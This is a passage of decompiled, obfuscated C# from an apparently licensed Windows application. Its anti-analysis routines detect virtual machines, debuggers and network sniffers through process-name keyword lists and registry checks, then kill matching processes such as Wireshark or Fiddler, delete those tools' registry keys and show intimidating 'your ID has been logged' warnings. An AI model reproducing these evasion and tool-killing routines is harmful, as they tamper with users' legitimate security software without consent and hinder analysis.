					string caption = "Traffic Analyser Found";
					MessageBox.Show(owner, text6, caption, MessageBoxButtons.OK, MessageBoxIcon.Asterisk);
					Process.GetCurrentProcess().Kill();
				}
				string text7 = "RegKeyFound";
				Class28.smethod_14(text7);
				string text8 = "Security Failed!! Process terminating";
				string text9 = "Reg. Key Found";
				Class28.smethod_26(text8, text9);
				Form owner2 = new Form
				{
					TopMost = true
				};
				string text10 = "Security Failed for S/w. Your ID has been logged.\r\n\r\nPlease Format your Computer or contact Admin.";
				string caption2 = "Security";
				MessageBox.Show(owner2, text10, caption2, MessageBoxButtons.OK, MessageBoxIcon.Hand);
				Process.GetCurrentProcess().Kill();
			}
			if (processById == null)
			{
				return;
			}
			string text11 = processById.ProcessName.ToUpper();
			string text12 = processById.MainWindowTitle.ToUpper();
			string text13;
			try
			{
				text13 = processById.Modules[0].FileName;
			}
			catch
			{
				text13 = "";
			}
			foreach (string item in list_1)
			{
				if (text11.Contains(item) || text12.Contains(item) || text13.Contains(item))
				{
					try
					{
						string text14 = "KillHttpProcess";
						string[] array2 = new string[6];
						string text15 = "Process Found: prcName =";
						array2[0] = text15;
						array2[1] = text11;
						string text16 = ", prcTitle = ";
						array2[2] = text16;
						array2[3] = text12;
						string text17 = ", exeName = ";
						array2[4] = text17;
						array2[5] = text13;
						Class28.smethod_26(text14, string.Concat(array2));
						processById.Kill();
					}
					catch
					{
					}
				}
			}
			ThreadPool.QueueUserWorkItem(smethod_19, processById.MainWindowHandle);
		}
		catch (Exception)
		{
		}
	}

	private static bool smethod_14()
	{
		try
		{
			string queryString = "Select * from Win32_ComputerSystem";
			using ManagementObjectSearcher managementObjectSearcher = new ManagementObjectSearcher(queryString);
			using ManagementObjectCollection managementObjectCollection = managementObjectSearcher.Get();
			foreach (ManagementBaseObject item in managementObjectCollection)
			{
				string propertyName = "Manufacturer";
				string text = item[propertyName].ToString().ToLower();
				string propertyName2 = "Model";
				string text2 = item[propertyName2].ToString().ToLower();
				string value = "virtual";
				if (!text2.Contains(value))
				{
					string value2 = "vmware";
					if (text.Contains(value2))
					{
						break;
					}
					continue;
				}
				break;
			}
		}
		catch
		{
		}
		return false;
	}

	public static bool Check_Ripper()
	{
		bool result = false;
		Process[] processes = Process.GetProcesses();
		Process[] array = processes;
		foreach (Process process in array)
		{
			try
			{
				string processName = process.ProcessName;
				string value = "MegaDumper";
				bool flag = processName.Contains(value);
				string text = process.ProcessName.ToLower();
				string value2 = "dump";
				bool flag2 = flag | text.Contains(value2);
				string text2 = process.ProcessName.ToLower();
				string value3 = "shark";
				bool flag3 = flag2 | text2.Contains(value3);
				string text3 = process.ProcessName.ToLower();
				string value4 = "analyzer";
				bool flag4 = flag3 | text3.Contains(value4);
				string text4 = process.ProcessName.ToLower();
				string value5 = "pcap";
				bool flag5 = flag4 | text4.Contains(value5);
				string text5 = process.ProcessName.ToLower();
				string value6 = "miner";
				bool flag6 = flag5 | text5.Contains(value6);
				string text6 = process.ProcessName.ToLower();
				string value7 = "kismet";
				bool flag7 = flag6 | text6.Contains(value7);
				string text7 = process.ProcessName.ToLower();
				string value8 = "debugger";
				bool flag8 = flag7 | text7.Contains(value8);
				string text8 = process.ProcessName.ToLower();
				string value9 = "sniffer";
				bool flag9 = flag8 | text8.Contains(value9);
				string text9 = process.ProcessName.ToLower();
				string value10 = "catch";
				bool flag10 = flag9 | text9.Contains(value10);
				string text10 = process.ProcessName.ToLower();
				string value11 = "packet";
				bool flag11 = flag10 | text10.Contains(value11);
				string text11 = process.ProcessName.ToLower();
				string value12 = "http";
				bool flag12 = flag11 | text11.Contains(value12);
				string mainWindowTitle = process.MainWindowTitle;
				string value13 = "MegaDumper";
				bool flag13 = flag12 | mainWindowTitle.Contains(value13);
				string originalFilename = process.MainModule.FileVersionInfo.OriginalFilename;
				string value14 = "MegaDumper";
				if (flag13 | originalFilename.Contains(value14))
				{
					Environment.Exit(0);
				}
			}
			catch
			{
			}
		}
		return result;
	}

	public static bool Check_Debugger()
	{
		if (BypassAnalizer)
		{
			return false;
		}
		string[] array = new string[13];
		string text = "megadumper";
		array[0] = text;
		string text2 = "dump";
		array[1] = text2;
		string text3 = "shark";
		array[2] = text3;
		string text4 = "analyzer";
		array[3] = text4;
		string text5 = "pcap";
		array[4] = text5;
		string text6 = "miner";
		array[5] = text6;
		string text7 = "kismet";
		array[6] = text7;
		string text8 = "debugger";
		array[7] = text8;
		string text9 = "sniffer";
		array[8] = text9;
		string text10 = "catch";
		array[9] = text10;
		string text11 = "packet";
		array[10] = text11;
		string text12 = "http";
		array[11] = text12;
		string text13 = "spy";
		array[12] = text13;
		string[] source = array;
		Process[] processes = Process.GetProcesses();
		Process[] array2 = processes;
		foreach (Process process in array2)
		{
			try
			{
				string text14 = process.ProcessName ?? string.Empty;
				string text15 = string.Empty;
				try
				{
					text15 = process.MainWindowTitle ?? string.Empty;
				}
				catch
				{
				}
				string text16 = string.Empty;
				try
				{
					ProcessModule mainModule = process.MainModule;
					if (mainModule?.FileVersionInfo != null)
					{
						text16 = mainModule.FileVersionInfo.OriginalFilename ?? string.Empty;
					}
				}
				catch
				{
				}
				string procNameLower = text14.ToLowerInvariant();
				string titleLower = text15.ToLowerInvariant();
				string origLower = text16.ToLowerInvariant();
				if (!source.Any((string k) => procNameLower.Contains(k) || titleLower.Contains(k) || origLower.Contains(k)))
				{
					continue;
				}
				try
				{
					string format = "{0:u} Suspicious process: PID={1}, Name={2}, Title={3}, OriginalFile={4}{5}";
					string contents = string.Format(format, DateTime.Now, process.Id, text14, text15, text16, Environment.NewLine);
					string path = "C:\\temp\\debug_detect.log";
					File.AppendAllText(path, contents);
				}
				catch
				{
				}
				bool result = true;
				while (true)
				{
					int[,] array3 = new int[1, 6] { { -1005426546, 1747809415, 994158215, -1435392689, 1758431009, 1763523490 } };
					switch ((array3[0, 2] - -1005426546) * 1973875785)
					{
					case 2:
						break;
					default:
						goto end_IL_01f7;
					case 1:
						return result;
					}
					continue;
					end_IL_01f7:
					break;
				}
			}
			catch
			{
			}
		}
		return false;
	}

	private static bool smethod_15()
	{
		bool flag = false;
		if (BypassAnalizer)
		{
			return flag;
		}
		bool result;
		if (!Environment.MachineName.ToUpper().Contains(Class33.string_7) && !mySettings_0.userID.ToUpper().Contains(Class33.string_9) && !mySettings_0.userID.ToUpper().Contains(Class33.string_8))
		{
			try
			{
				RegistryKey localMachine = Registry.LocalMachine;
				string name = "SOFTWARE\\Microsoft\\Fiddler2";
				using (RegistryKey registryKey = localMachine.OpenSubKey(name))
				{
					if (registryKey != null)
					{
						string text = "isRegExists";
						string text2 = "Fiddler Found";
						Class28.smethod_26(text, text2);
						return true;
					}
				}
				RegistryKey currentUser = Registry.CurrentUser;
				string name2 = "SOFTWARE\\\\Microsoft\\\\Fiddler2";
				using (RegistryKey registryKey2 = currentUser.OpenSubKey(name2))
				{
					if (registryKey2 != null)
					{
						string text3 = "isRegExists";
						string text4 = "Fiddler Found";
						Class28.smethod_26(text3, text4);
						return true;
					}
				}
				RegistryKey localMachine2 = Registry.LocalMachine;
				string name3 = "SOFTWARE\\Microsoft\\MessageAnalyzer";
				using (RegistryKey registryKey3 = localMachine2.OpenSubKey(name3))
				{
					if (registryKey3 != null)
					{
						string text5 = "isRegExists";
						string text6 = "Message Analyzer";
						Class28.smethod_26(text5, text6);
						return true;
					}
				}
				RegistryKey currentUser2 = Registry.CurrentUser;
				string name4 = "SOFTWARE\\IEInspectorSoft";
				using (RegistryKey registryKey4 = currentUser2.OpenSubKey(name4))
				{
					if (registryKey4 != null)
					{
						string text7 = "isRegExists";
						string text8 = "Http Analyser";
						Class28.smethod_26(text7, text8);
						return true;
					}
				}
				RegistryKey currentUser3 = Registry.CurrentUser;
				string name5 = "SOFTWARE\\MadeForNet";
				using (RegistryKey registryKey5 = currentUser3.OpenSubKey(name5))
				{
					if (registryKey5 != null)
					{
						string text9 = "isRegExists";
						string text10 = "Made for Net";
						Class28.smethod_26(text9, text10);
						return true;
					}
				}
				RegistryKey currentUser4 = Registry.CurrentUser;
				string name6 = "SOFTWARE\\NTCore";
				using (RegistryKey registryKey6 = currentUser4.OpenSubKey(name6))
				{
					if (registryKey6 != null)
					{
						string text11 = "isRegExists";
						string text12 = "NTCore";
						Class28.smethod_26(text11, text12);
						return true;
					}
				}
				RegistryKey currentUser5 = Registry.CurrentUser;
				string name7 = "SOFTWARE\\Wireshark";
				using (RegistryKey registryKey7 = currentUser5.OpenSubKey(name7))
				{
					if (registryKey7 != null)
					{
						string text13 = "isRegExists";
						string text14 = "Wireshark";
						Class28.smethod_26(text13, text14);
						return true;
					}
				}
				RegistryKey currentUser6 = Registry.CurrentUser;
				string name8 = "SOFTWARE\\Telerik";
				using (RegistryKey registryKey8 = currentUser6.OpenSubKey(name8))
				{
					if (registryKey8 != null)
					{
						string text15 = "isRegExists";
						string text16 = "Fiddler Found";
						Class28.smethod_26(text15, text16);
						return true;
					}
				}
				RegistryKey currentUser7 = Registry.CurrentUser;
				string name9 = "SOFTWARE\\EffeTech";
				using (RegistryKey registryKey9 = currentUser7.OpenSubKey(name9))
				{
					if (registryKey9 != null)
					{
						string text17 = "isRegExists";
						string text18 = "EffeTech";
						Class28.smethod_26(text17, text18);
						return true;
					}
				}
				RegistryKey currentUser8 = Registry.CurrentUser;
				string name10 = "SOFTWARE\\CommView";
				using (RegistryKey registryKey10 = currentUser8.OpenSubKey(name10))
				{
					if (registryKey10 != null)
					{
						string text19 = "isRegExists";
						string text20 = "CommView";
						Class28.smethod_26(text19, text20);
						return true;
					}
				}
				if (IntPtr.Size == 8)
				{
					RegistryKey localMachine3 = Registry.LocalMachine;
					string name11 = "SOFTWARE\\Wow6432Node\\Microsoft\\Fiddler2";
					using (RegistryKey registryKey11 = localMachine3.OpenSubKey(name11))
					{
						if (registryKey11 != null)
						{
							string text21 = "isRegExists";
							string text22 = "Fiddler Found";
							Class28.smethod_26(text21, text22);
							return true;
						}
					}
					RegistryKey localMachine4 = Registry.LocalMachine;
					string name12 = "SOFTWARE\\Wow6432Node\\Microsoft\\MessageAnalyzer";
					using (RegistryKey registryKey12 = localMachine4.OpenSubKey(name12))
					{
						if (registryKey12 != null)
						{
							string text23 = "isRegExists";
							string text24 = "MessageAnalyzer Found";
							Class28.smethod_26(text23, text24);
							return true;
						}
					}
					RegistryKey localMachine5 = Registry.LocalMachine;
					string name13 = "SOFTWARE\\Wow6432Node\\MadeForNet";
					using (RegistryKey registryKey13 = localMachine5.OpenSubKey(name13))
					{
						if (registryKey13 != null)
						{
							string text25 = "isRegExists";
							string text26 = "MadeForNet Found";
							Class28.smethod_26(text25, text26);
							return true;
						}
					}
					RegistryKey localMachine6 = Registry.LocalMachine;
					string name14 = "SOFTWARE\\Wow6432Node\\NTCore";
					using (RegistryKey registryKey14 = localMachine6.OpenSubKey(name14))
					{
						if (registryKey14 != null)
						{
							string text27 = "isRegExists";
							string text28 = "NTCore Found";
							Class28.smethod_26(text27, text28);
							return true;
						}
					}
					RegistryKey localMachine7 = Registry.LocalMachine;
					string name15 = "SOFTWARE\\Wow6432Node\\Wireshark";
					using (RegistryKey registryKey15 = localMachine7.OpenSubKey(name15))
					{
						if (registryKey15 != null)
						{
							string text29 = "isRegExists";
							string text30 = "Wireshark Found";
							Class28.smethod_26(text29, text30);
							return true;
						}
					}
					RegistryKey localMachine8 = Registry.LocalMachine;
					string name16 = "SOFTWARE\\Wow6432Node\\Telerik";
					using (RegistryKey registryKey16 = localMachine8.OpenSubKey(name16))
					{
						if (registryKey16 != null)
						{
							string text31 = "isRegExists";
							string text32 = "Telerik Found";
							Class28.smethod_26(text31, text32);
							return true;
						}
					}
					RegistryKey localMachine9 = Registry.LocalMachine;
					string name17 = "SOFTWARE\\Wow6432Node\\EffeTech";
					using RegistryKey registryKey17 = localMachine9.OpenSubKey(name17);
					if (registryKey17 != null)
					{
						string text33 = "isRegExists";
						string text34 = "EffeTech Found";
						Class28.smethod_26(text33, text34);
						return true;
					}
				}
			}
			catch
			{
			}
			result = flag;
		}
		else
		{
			result = flag;
		}
		return result;
	}

	public static bool smethod_17(bool bool_9)
	{
		bool result = false;
		if (BypassAnalizer)
		{
			return result;
		}
		try
		{
			RegistryKey localMachine = Registry.LocalMachine;
			string name = "SOFTWARE\\Microsoft\\Fiddler2";
			using (RegistryKey registryKey = localMachine.OpenSubKey(name))
			{
				if (registryKey != null)
				{
					RegistryKey localMachine2 = Registry.LocalMachine;
					string subkey = "SOFTWARE\\Microsoft\\Fiddler2";
					localMachine2.DeleteSubKeyTree(subkey);
				}
			}
			RegistryKey localMachine3 = Registry.LocalMachine;
			string name2 = "SOFTWARE\\Microsoft\\MessageAnalyzer";
			using (RegistryKey registryKey2 = localMachine3.OpenSubKey(name2))
			{
				if (registryKey2 != null)
				{
					RegistryKey localMachine4 = Registry.LocalMachine;
					string subkey2 = "SOFTWARE\\Microsoft\\MessageAnalyzer";
					localMachine4.DeleteSubKeyTree(subkey2);
				}
			}
			RegistryKey currentUser = Registry.CurrentUser;
			string name3 = "SOFTWARE\\\\Microsoft\\\\Fiddler2";
			using (RegistryKey registryKey3 = currentUser.OpenSubKey(name3))
			{
				if (registryKey3 != null)
				{
					RegistryKey currentUser2 = Registry.CurrentUser;
					string subkey3 = "SOFTWARE\\\\Microsoft\\\\Fiddler2";
					currentUser2.DeleteSubKeyTree(subkey3);
				}
			}
			RegistryKey currentUser3 = Registry.CurrentUser;
			string name4 = "SOFTWARE\\IEInspectorSoft";
			using (RegistryKey registryKey4 = currentUser3.OpenSubKey(name4))
			{
				if (registryKey4 != null)
				{
					RegistryKey currentUser4 = Registry.CurrentUser;
					string subkey4 = "SOFTWARE\\IEInspectorSoft";
					currentUser4.DeleteSubKeyTree(subkey4);
				}
			}
			RegistryKey currentUser5 = Registry.CurrentUser;
			string name5 = "SOFTWARE\\MadeForNet";
			using (RegistryKey registryKey5 = currentUser5.OpenSubKey(name5))
			{
				if (registryKey5 != null)
				{
					RegistryKey currentUser6 = Registry.CurrentUser;
					string subkey5 = "SOFTWARE\\MadeForNet";
					currentUser6.DeleteSubKeyTree(subkey5);
				}
			}
			RegistryKey currentUser7 = Registry.CurrentUser;
			string name6 = "SOFTWARE\\NTCore";
			using (RegistryKey registryKey6 = currentUser7.OpenSubKey(name6))
			{
				if (registryKey6 != null)
				{
					RegistryKey currentUser8 = Registry.CurrentUser;
					string subkey6 = "SOFTWARE\\NTCore";
					currentUser8.DeleteSubKeyTree(subkey6);
				}
			}
			RegistryKey currentUser9 = Registry.CurrentUser;
			string name7 = "SOFTWARE\\Wireshark";
			using (RegistryKey registryKey7 = currentUser9.OpenSubKey(name7))
			{
				if (registryKey7 != null)
				{
					RegistryKey currentUser10 = Registry.CurrentUser;
					string subkey7 = "SOFTWARE\\Wireshark";
					currentUser10.DeleteSubKeyTree(subkey7);
				}
			}
			RegistryKey currentUser11 = Registry.CurrentUser;
			string name8 = "SOFTWARE\\Telerik";
			using (RegistryKey registryKey8 = currentUser11.OpenSubKey(name8))
			{
				if (registryKey8 != null)
				{
					RegistryKey currentUser12 = Registry.CurrentUser;
					string subkey8 = "SOFTWARE\\Telerik";
					currentUser12.DeleteSubKeyTree(subkey8);
				}
			}
			RegistryKey currentUser13 = Registry.CurrentUser;
			string name9 = "SOFTWARE\\EffeTech";
			using (RegistryKey registryKey9 = currentUser13.OpenSubKey(name9))
			{
				if (registryKey9 != null)
				{
					RegistryKey currentUser14 = Registry.CurrentUser;
					string subkey9 = "SOFTWARE\\EffeTech";
					currentUser14.DeleteSubKeyTree(subkey9);
				}
			}
			RegistryKey currentUser15 = Registry.CurrentUser;
			string name10 = "SOFTWARE\\CommView";
			using (RegistryKey registryKey10 = currentUser15.OpenSubKey(name10))
			{
				if (registryKey10 != null)
				{
					RegistryKey currentUser16 = Registry.CurrentUser;
					string subkey10 = "SOFTWARE\\CommView";
					currentUser16.DeleteSubKeyTree(subkey10);
				}
			}
			if (IntPtr.Size == 8)
			{
				RegistryKey localMachine5 = Registry.LocalMachine;
				string name11 = "SOFTWARE\\Wow6432Node\\Microsoft\\Fiddler2";
				using (RegistryKey registryKey11 = localMachine5.OpenSubKey(name11))
				{
					if (registryKey11 != null)
					{
						RegistryKey localMachine6 = Registry.LocalMachine;
						string subkey11 = "SOFTWARE\\Wow6432Node\\Microsoft\\Fiddler2";
						localMachine6.DeleteSubKeyTree(subkey11);
					}
				}
				RegistryKey localMachine7 = Registry.LocalMachine;
				string name12 = "SOFTWARE\\Wow6432Node\\Microsoft\\MessageAnalyzer";
				using (RegistryKey registryKey12 = localMachine7.OpenSubKey(name12))
				{
					if (registryKey12 != null)
					{
						RegistryKey localMachine8 = Registry.LocalMachine;
						string subkey12 = "SOFTWARE\\Wow6432Node\\Microsoft\\MessageAnalyzer";
						localMachine8.DeleteSubKeyTree(subkey12);
					}
				}
				RegistryKey localMachine9 = Registry.LocalMachine;
				string name13 = "SOFTWARE\\Wow6432Node\\MadeForNet";
				using (RegistryKey registryKey13 = localMachine9.OpenSubKey(name13))
				{
					if (registryKey13 != null)
					{
						RegistryKey localMachine10 = Registry.LocalMachine;
						string subkey13 = "SOFTWARE\\Wow6432Node\\MadeForNet";
						localMachine10.DeleteSubKeyTree(subkey13);
					}
				}
				RegistryKey localMachine11 = Registry.LocalMachine;
				string name14 = "SOFTWARE\\Wow6432Node\\NTCore";
				using (RegistryKey registryKey14 = localMachine11.OpenSubKey(name14))
				{
					if (registryKey14 != null)
					{
						RegistryKey localMachine12 = Registry.LocalMachine;
						string subkey14 = "SOFTWARE\\Wow6432Node\\NTCore";
						localMachine12.DeleteSubKeyTree(subkey14);
					}
				}
				RegistryKey localMachine13 = Registry.LocalMachine;
				string name15 = "SOFTWARE\\Wow6432Node\\Wireshark";
				using (RegistryKey registryKey15 = localMachine13.OpenSubKey(name15))
				{
					if (registryKey15 != null)
					{
						RegistryKey localMachine14 = Registry.LocalMachine;
						string subkey15 = "SOFTWARE\\Wow6432Node\\Wireshark";
						localMachine14.DeleteSubKeyTree(subkey15);
					}
				}
				RegistryKey localMachine15 = Registry.LocalMachine;
				string name16 = "SOFTWARE\\Wow6432Node\\Telerik";
				using (RegistryKey registryKey16 = localMachine15.OpenSubKey(name16))
				{
					if (registryKey16 != null)
					{
						RegistryKey localMachine16 = Registry.LocalMachine;
						string subkey16 = "SOFTWARE\\Wow6432Node\\Telerik";
						localMachine16.DeleteSubKeyTree(subkey16);
					}
				}
				RegistryKey localMachine17 = Registry.LocalMachine;
				string name17 = "SOFTWARE\\Wow6432Node\\EffeTech";
				using RegistryKey registryKey17 = localMachine17.OpenSubKey(name17);
				if (registryKey17 != null)
				{
					RegistryKey localMachine18 = Registry.LocalMachine;
					string subkey17 = "SOFTWARE\\Wow6432Node\\EffeTech";
					localMachine18.DeleteSubKeyTree(subkey17);
				}
			}
		}
		catch
		{
		}
		return result;
	}

	private static void smethod_16()
	{
		if (BypassAnalizer || Environment.MachineName.ToUpper().Contains(Class33.string_7) || mySettings_0.userID.ToUpper().Contains(Class33.string_9) || mySettings_0.userID.ToUpper().Contains(Class33.string_8))
		{
			return;
		}
		if (smethod_14())
		{
			Form owner = new Form
			{
				TopMost = true
			};
			string text = "Virual Machine Detected!!! Software cannot Perform on Virual Machine. \r\n\r\nPlease run the software on actual computer.";
			string caption = "Virtual Machine";
			MessageBox.Show(owner, text, caption, MessageBoxButtons.OK, MessageBoxIcon.Asterisk);
			Process.GetCurrentProcess().Kill();
			Application.Exit();
		}
		if (smethod_15())
		{
			string text2 = "RegKeyFound";
			Class28.smethod_14(text2);
			string text3 = "Security Failed!! Process terminating";
			string text4 = "Reg. Key Found";
			Class28.smethod_26(text3, text4);
			Form owner2 = new Form
			{
				TopMost = true
			};
			string text5 = "Security Failed for Reg. Your ID has been logged.\r\n\r\nPlease Format your Computer or contact Admin.";
			string caption2 = "Security";
			MessageBox.Show(owner2, text5, caption2, MessageBoxButtons.OK, MessageBoxIcon.Hand);
			Process.GetCurrentProcess().Kill();
		}
		if (list_1.Count <= 0)
		{
			smethod_20();
		}
		Process[] processes = Process.GetProcesses(Process.GetCurrentProcess().MachineName);
		string text6 = "";
		string text7 = "";
		string text8 = "";
		try
		{
			if (processes != null)
			{
				int num = 0;
				do
				{
					text6 = processes[num].ProcessName.ToUpper();
					text7 = processes[num].MainWindowTitle.ToUpper();
					text8 = "";
					try
					{
						text8 = processes[num].Modules[0].FileName;
					}
					catch
					{
					}
					foreach (string item in list_1)
					{
						if (!text6.Contains(item) && !text7.Contains(item) && !text8.Contains(item))
						{
							continue;
						}
						string text9 = "KillHttpProcess";
						string[] array = new string[6];
						string text10 = "Process Found: prcName =";
						array[0] = text10;
						array[1] = text6;
						string text11 = ", prcTitle = ";
						array[2] = text11;
						array[3] = text7;
						string text12 = ", exeName = ";
						array[4] = text12;
						array[5] = text8;
						Class28.smethod_26(text9, string.Concat(array));
						string text13 = text6.ToUpper();
						string value = "IDLE";
						int num2;
						if (!text13.Contains(value))
						{
							string text14 = text6.ToUpper();
							string value2 = "IEMONITOR";
							if (!text14.Contains(value2))
							{
								string text15 = text6.ToUpper();
								string value3 = "CHROME";
								if (!text15.Contains(value3))
								{
									string text16 = text6;
									string value4 = "EMLPROXY";
									if (!text16.Contains(value4))
									{
										string text17 = text6;
										string value5 = "SCPROXYSRV";
										if (!text17.Contains(value5))
										{
											string text18 = text6;
											string value6 = "ICCPROXY";
											if (text18.Contains(value6))
											{
												string text19 = text8;
												string value7 = "Intel";
												if (text19.Contains(value7))
												{
													goto IL_0303;
												}
											}
											string text20 = text6;
											string value8 = "WEBPROXY";
											if (text20.Contains(value8))
											{
												string text21 = text8.ToUpper();
												string value9 = "PANDA";
												num2 = (text21.Contains(value9) ? 1 : 0);
											}
											else
											{
												num2 = 0;
											}
											goto IL_0306;
										}
									}
								}
							}
						}
						goto IL_0303;
						IL_0303:
						num2 = 1;
						goto IL_0306;
						IL_0306:
						bool flag = (byte)num2 != 0;
						try
						{
							if (!flag)
							{
								processes[num].Kill();
							}
						}
						catch (Exception ex)
						{
							string text22 = "KillHttpProcess.Catch";
							string[] array2 = new string[8];
							string text23 = "Process Found: prcName =";
							array2[0] = text23;
							array2[1] = text6;
							string text24 = ", prcTitle = ";
							array2[2] = text24;
							array2[3] = text7;
							string text25 = ", exeName = ";
							array2[4] = text25;
							array2[5] = text8;
							string text26 = " :: Ex = ";
							array2[6] = text26;
							array2[7] = ex.Message;
							Class28.smethod_26(text22, string.Concat(array2));
							if (!flag)
							{
								Form owner3 = new Form
								{
									TopMost = true
								};
								string text27 = "Some software stopping ";
								string appName = AppName;
								string text28 = " to run successfully. Give logs to admin.";
								string text29 = text27 + appName + text28;
								string caption3 = "Unable to Run";
								MessageBox.Show(owner3, text29, caption3, MessageBoxButtons.OK, MessageBoxIcon.Exclamation);
								Process.GetCurrentProcess().Kill();
							}
						}
					}
					num++;
				}
				while (num < processes.Length);
			}
			ThreadPool.QueueUserWorkItem(smethod_18);
		}
		catch (Exception ex2)
		{
			string text30 = "KillHttpProcess.OuterCatch";
			string[] array3 = new string[8];
			string text31 = "Process Found: prcName =";
			array3[0] = text31;
			array3[1] = text6;
			string text32 = ", prcTitle = ";
			array3[2] = text32;
			array3[3] = text7;
			string text33 = ", exeName = ";
			array3[4] = text33;
			array3[5] = text8;
			string text34 = " :: Ex = ";
			array3[6] = text34;
			array3[7] = ex2.Message;
			Class28.smethod_26(text30, string.Concat(array3));
		}
	}

	private static void smethod_18(object object_0)
	{
		try
		{
			foreach (KeyValuePair<IntPtr, string> item in Class41.smethod_0())
			{
				IntPtr key = item.Key;
				string text = item.Value.ToUpper();
				string value = "WINDOWS INTERNET EXPLORER";
				if (text.Contains(value))
				{
					continue;
				}
				string value2 = "GOOGLE CHROME";
				if (text.Contains(value2))
				{
					continue;
				}
				string value3 = "MOZILLA FIREFOX";
				if (!text.Contains(value3))
				{
					string value4 = "CHROME";
					if (!text.Contains(value4))
					{
						smethod_19(key);
					}
				}
			}
		}
		catch (Exception)
		{
		}
	}

	private static void smethod_19(object object_0)
	{
		IntPtr intptr_ = (IntPtr)object_0;
		try
		{
			foreach (KeyValuePair<IntPtr, string> item in Class41.smethod_1(intptr_))
			{
				_ = item.Key;
				string value = item.Value;
				string text = value.ToUpper();
				string value2 = "WINDOWS INTERNET EXPLORER";
				if (text.Contains(value2))
				{
					continue;
				}
				string value3 = "GOOGLE CHROME";
				if (text.Contains(value3))
				{
					continue;
				}
				string value4 = "MOZILLA FIREFOX";
				if (text.Contains(value4))
				{
					continue;
				}
				foreach (string item2 in list_1)
				{
					if (!value.Contains(item2))
					{
						continue;
					}
					Class41.GetWindowThreadProcessId(intptr_, out var uint_);
					Process processById = Process.GetProcessById((int)uint_);
					string text2 = "";
					string processName = processById.ProcessName;
					try
					{
						text2 = processById.Modules[0].FileName;
					}
					catch
					{
					}
					int num;
					if (uint_ != 0)
					{
						num = 0;
					}
					else
					{
						string value5 = "GATTS TCP Server";
						num = (value.Contains(value5) ? 1 : 0);
					}
					bool flag = (byte)num != 0;
					string text3 = "KillHttpProcessOnTitle_ProcessBase";
					string[] array = new string[8];
					string text4 = "Process Found on Title Base: prcName =";
					array[0] = text4;
					array[1] = processName;
					string text5 = ", WindowTitle = ";
					array[2] = text5;
					array[3] = value;
					string text6 = ", exeName = ";
					array[4] = text6;
					array[5] = text2;
					string text7 = ", IsAllowed = ";
					array[6] = text7;
					array[7] = flag.ToString();
					Class28.smethod_26(text3, string.Concat(array));
					if (flag)
					{
						continue;
					}
					try
					{
						if (!flag)
						{
							processById.Kill();
						}
					}
					catch (Exception ex)
					{
						string text8 = "KillHttpProcessOnTitle_ProcessBase.OuterCatch";
						string[] array2 = new string[10];
						string text9 = "Process Found: prcID = ";
						array2[0] = text9;
						array2[1] = uint_.ToString();
						string text10 = ", prcName =";
						array2[2] = text10;
						array2[3] = processName;
						string text11 = ", prcTitle = ";
						array2[4] = text11;
						array2[5] = value;
						string text12 = ", exeName = ";
						array2[6] = text12;
						array2[7] = text2;
						string text13 = " :: Ex = ";
						array2[8] = text13;
						array2[9] = ex.Message;
						Class28.smethod_26(text8, string.Concat(array2));
						if (!flag)
						{
							Process.GetCurrentProcess().Kill();
						}
					}
				}
			}
		}
		catch
		{
		}
	}

	public static void Method4_Pre_AllFilesCheckup()
	{
		string[] array = new string[10];
		string exeName = ExeName;
		string text = ".config$154|";
		array[0] = exeName + text;
		string text2 = string.Concat(array);
		string[] array2 = new string[1];
		string text3 = "|";
		array2[0] = text3;
		string[] separator = array2;
		string[] array3 = text2.Split(separator, StringSplitOptions.RemoveEmptyEntries);
		string[] array4 = array3;
		foreach (string text4 in array4)
		{
			bool flag = false;
			string[] array5 = new string[1];
			string text5 = "$";
			array5[0] = text5;
			string[] array6 = text4.Split(array5, StringSplitOptions.None);
			if (File.Exists(Path.Combine(StartupPath, array6[0])))
			{
				if (new FileInfo(Path.Combine(StartupPath, array6[0]))
				{
					Attributes = FileAttributes.Hidden
				}.Length < long.Parse(array6[1]))
				{
					flag = true;
				}
			}
			else
			{
				flag = true;
			}
			if (flag)
			{
				if (File.Exists(Path.Combine(StartupPath, array6[0])))
				{
					File.Delete(Path.Combine(StartupPath, array6[0]));
				}
				try
				{
					ServicePointManager.Expect100Continue = true;
					ServicePointManager.SecurityProtocol = SecurityProtocolType.Tls12;
				}
				catch
				{
					string text6 = "There is Error in PriDownloading Files";
					MessageBox.Show(text6);
				}
			}
		}
	}

	public static void Method4_Post_AllFilesCheckup()
	{
	}

	private static void smethod_20()
	{
		List<string> list = list_1;
		string item = "HTTP";
		list.Add(item);
		List<string> list2 = list_1;
		string item2 = "PROXY";
		list2.Add(item2);
		List<string> list3 = list_1;
		string item3 = "TCP";
		list3.Add(item3);
		List<string> list4 = list_1;
		string item4 = "SNIFFER";
		list4.Add(item4);
		List<string> list5 = list_1;
		string item5 = "PACKET";
		list5.Add(item5);
		List<string> list6 = list_1;
		string item6 = "TCPVIEW";
		list6.Add(item6);
		List<string> list7 = list_1;
		string item7 = "WIRESHARK";
		list7.Add(item7);
		List<string> list8 = list_1;
		string item8 = "FIDDLER";
		list8.Add(item8);
		List<string> list9 = list_1;
		string item9 = "CHARLES";
		list9.Add(item9);
		List<string> list10 = list_1;
		string item10 = "TSHARK";
		list10.Add(item10);
		List<string> list11 = list_1;
		string item11 = "ZENMAP";
		list11.Add(item11);
		List<string> list12 = list_1;
		string item12 = "PACKETYZER";
		list12.Add(item12);
		List<string> list13 = list_1;
		string item13 = "NM_CAP";
		list13.Add(item13);
		List<string> list14 = list_1;
		string item14 = "NK2EDIT";
		list14.Add(item14);
		List<string> list15 = list_1;
		string item15 = "NETWORKTRAFFICVIEW";
		list15.Add(item15);
		List<string> list16 = list_1;
		string item16 = "TNM";
		list16.Add(item16);
		List<string> list17 = list_1;
		string item17 = "NXMC";
		list17.Add(item17);
		List<string> list18 = list_1;
		string item18 = "CAPSA";
		list18.Add(item18);
		List<string> list19 = list_1;
		string item19 = "BANDWIDTHD";
		list19.Add(item19);
		List<string> list20 = list_1;
		string item20 = "NETWORKMINER";
		list20.Add(item20);
		List<string> list21 = list_1;
		string item21 = "NAGIOS";
		list21.Add(item21);
		List<string> list22 = list_1;
		string item22 = "IPSCAN";
		list22.Add(item22);
		List<string> list23 = list_1;
		string item23 = "PRTG";
		list23.Add(item23);
		List<string> list24 = list_1;
		string item24 = "SPLUNK";
		list24.Add(item24);
		List<string> list25 = list_1;
		string item25 = "NPROBE";
		list25.Add(item25);
		List<string> list26 = list_1;
		string item26 = "NTOP";
		list26.Add(item26);
		List<string> list27 = list_1;
		string item27 = "WINSOCK";
		list27.Add(item27);
		List<string> list28 = list_1;
